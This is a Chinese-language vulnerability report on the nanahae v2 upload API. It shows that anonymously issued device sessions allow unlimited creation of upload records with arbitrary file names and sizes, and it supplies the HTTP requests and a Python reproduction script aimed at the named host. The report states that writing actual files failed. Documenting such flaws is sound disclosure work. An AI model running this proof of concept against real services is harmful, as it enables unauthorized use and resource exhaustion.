# nanahae /api/v2/uploads 未鉴权创建上传记录（匿名设备会话即门槛）

目标：`https://<HOST>`（自研 v2 文件上传服务）
归类：unauthorized（鉴权缺失）+ 上传通道预备
利用上限：仅能创建 PENDING 上传记录（任意 fileName / 声明至多 2GB / 无配额），**未能实际落盘**（分块强制 A256GCM）。

## 0. 前置
- HTTPS 可达，前面可能挂 Cloudflare。
- 无需账号、Cookie、后台权限。
- 绕开本机代理 / fake-IP：`curl --noproxy '*'`，python `ProxyHandler({})` / `trust_env=False`。

## 1. 匿名签发设备会话（本身即未鉴权）
```http
POST /api/v2/devices HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"deviceId":"2a7b6c1e-1111-4a56-9b1e-5b6a0d2f9c22","protocolVersion":"2.0"}
```
```http
HTTP/1.1 200
{"code":0,"message":"ok","data":{
  "sessionId":"<uuid>",
  "sessionToken":"<REDACTED>",
  "chunkSize":4194304,
  "maxFileSize":2147483648,
  "encryption":{"keyId":"<KEY_ID>","keyAlgorithm":"X25519-HKDF-SHA256",
                "contentAlgorithm":"A256GCM","publicKey":"<SERVER_X25519_PUB>",
                "aadTemplate":"v2|uploadId|chunkIndex"}}}
```
判据：无任何身份头却返回 sessionToken 与 maxFileSize/chunkSize/加密参数。

## 2. 用匿名 Bearer 创建上传记录（任意文件名 / 任意 fileSize）
```http
POST /api/v2/uploads HTTP/1.1
Host: <HOST>
Authorization: Bearer <SESSION_TOKEN>
Content-Type: application/json

{"fileName":"pentest.txt","fileSize":10,"fileId":"testfile-229d24fc",
 "encryption":{"keyId":"<KEY_ID>","keyAlgorithm":"X25519-HKDF-SHA256",
               "contentAlgorithm":"A256GCM",
               "clientEphemeralPublicKey":"<32B base64url>"}}
```
```http
HTTP/1.1 200
{"code":0,"message":"ok","data":{
  "uploadId":"<uuid>","fileId":"testfile-229d24fc",
  "chunkSize":4194304,"expectedChunks":1,"status":"PENDING",
  "aadTemplate":"v2|uploadId|chunkIndex"}}
```
- 同一匿名会话连续创建 6 次：全部 200，uploadId 互不相同 → 无按设备/IP 的创建配额。
- fileName 完全由调用方指定（服务端仅 NotBlank 校验，无路径/扩展名正则）。
- fileSize 可填 2147483648（2GB，服务端上限）。

## 3. 负控（证明"会话即唯一门槛"）
```http
POST /api/v2/uploads HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"fileName":"a.txt","fileSize":10,"fileId":"tf-1","encryption":{...}}
```
```http
HTTP/1.1 401
{"code":40120,"message":"upload session required","data":null}
```
伪造 Bearer 同样 401 ⇒ 鉴权只认"设备会话"，而会话匿名可签发。

## 4. 利用上限：分块强制 AEAD，无法伪造密文
```http
POST /api/v2/uploads/<uploadId>/chunks?chunkIndex=0 HTTP/1.1
Host: <HOST>
Authorization: Bearer <SESSION_TOKEN>
Content-Type: application/octet-stream

<26 bytes random>
```
```http
HTTP/1.1 400 {"code":40032,"message":"chunk authentication failed"}
```
body 长度 10 或 28（≠ 明文+16）→ `400 {"code":40007,"message":"encrypted chunk size mismatch"}`。

不能跳过内容直接收尾：
```http
POST /api/v2/finish HTTP/1.1
Body: {"finishId":"<uploadId>"}
→ HTTP/1.1 400 {"code":40005,"message":"all declared files must be completed before finish"}
```
即：分块内容必须是 X25519-HKDF 派生密钥下的 A256GCM 密文且长度=明文+16，缺少合法密文则永远停在 PENDING。

## 5. 字段边界（实测）
- `fileId`：必须匹配 `^[A-Za-z0-9._-]{1,64}$`。
- `fileName`：仅 NotBlank，无路径穿越过滤、无扩展名白名单。
- `fileSize`：上限 2147483648（2GB）；`chunkSize` 固定 4194304（4MB）。
- 创建侧：无 429、无配额、无 deviceId/IP 维度限制。

## 6. 复现脚本
```python
#!/usr/bin/env python3
# nanahae_v2_uploads_unauth.py <HOST>
import base64, json, os, ssl, sys, urllib.request, urllib.error

HOST = sys.argv[1] if len(sys.argv) > 1 else "nanahae.com"
BASE = "https://" + HOST
CTX = ssl.create_default_context()
OPENER = urllib.request.build_opener(
    urllib.request.ProxyHandler({}),          # 绕开本机代理
    urllib.request.HTTPSHandler(context=CTX),
)

def post(path, body, token=None, raw=False):
    data = body if raw else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST")
    req.add_header("Content-Type",
                   "application/octet-stream" if raw else "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with OPENER.open(req, timeout=20) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

# 1) 匿名设备会话
st, txt = post("/api/v2/devices",
               {"deviceId": "2a7b6c1e-1111-4a56-9b1e-5b6a0d2f9c22",
                "protocolVersion": "2.0"})
print("[1] devices:", st, txt)
d = json.loads(txt)["data"]
token, enc = d["sessionToken"], d["encryption"]
print("    chunkSize=%s maxFileSize=%s keyId=%s" %
      (d["chunkSize"], d["maxFileSize"], enc["keyId"]))

# 2) 匿名创建上传记录
eph = base64.urlsafe_b64encode(os.urandom(32)).rstrip(b"=").decode()
body = {"fileName": "pentest.txt", "fileSize": 10,
        "fileId": "testfile-" + os.urandom(4).hex(),
        "encryption": {"keyId": enc["keyId"],
                       "keyAlgorithm": enc["keyAlgorithm"],
                       "contentAlgorithm": enc["contentAlgorithm"],
                       "clientEphemeralPublicKey": eph}}
st, txt = post("/api/v2/uploads", body, token)
print("[2] uploads(anon bearer):", st, txt)
up = json.loads(txt)["data"] if st == 200 else {}

# 3) 负控：去掉 Bearer
st, txt = post("/api/v2/uploads", body)
print("[3] uploads(no bearer):", st, txt)

# 4) 边界：随机密文分块（预期 40032，证明无法伪造内容）
if up.get("uploadId"):
    st, txt = post("/api/v2/uploads/%s/chunks?chunkIndex=0" % up["uploadId"],
                   os.urandom(26), token, raw=True)
    print("[4] chunk(random):", st, txt)
    st, txt = post("/api/v2/finish", {"finishId": up["uploadId"]}, token)
    print("[5] finish:", st, txt)
```
运行：`python3 nanahae_v2_uploads_unauth.py <HOST>`

## 7. 影响与如实边界
- 成立：零身份可无限量创建 PENDING 上传记录（每条声明至多 2GB），消耗会话/存储配额；fileName 任意、大小任意，落盘通道已就位。
- 未成立：实际写入文件 / 任意文件上传 / GetShell。分块强制 A256GCM（长度=明文+16）且密钥由 X25519-HKDF 派生，无合法密文无法通过 `chunk authentication failed`。
- 证伪条件：
  1) 不带 Authorization 或伪造 Bearer 也能创建 → "会话即门槛"不成立；
  2) 同一 deviceId/IP 创建被限流/配额拒绝 → 资源耗尽结论不成立（实测 6/6 均 200）。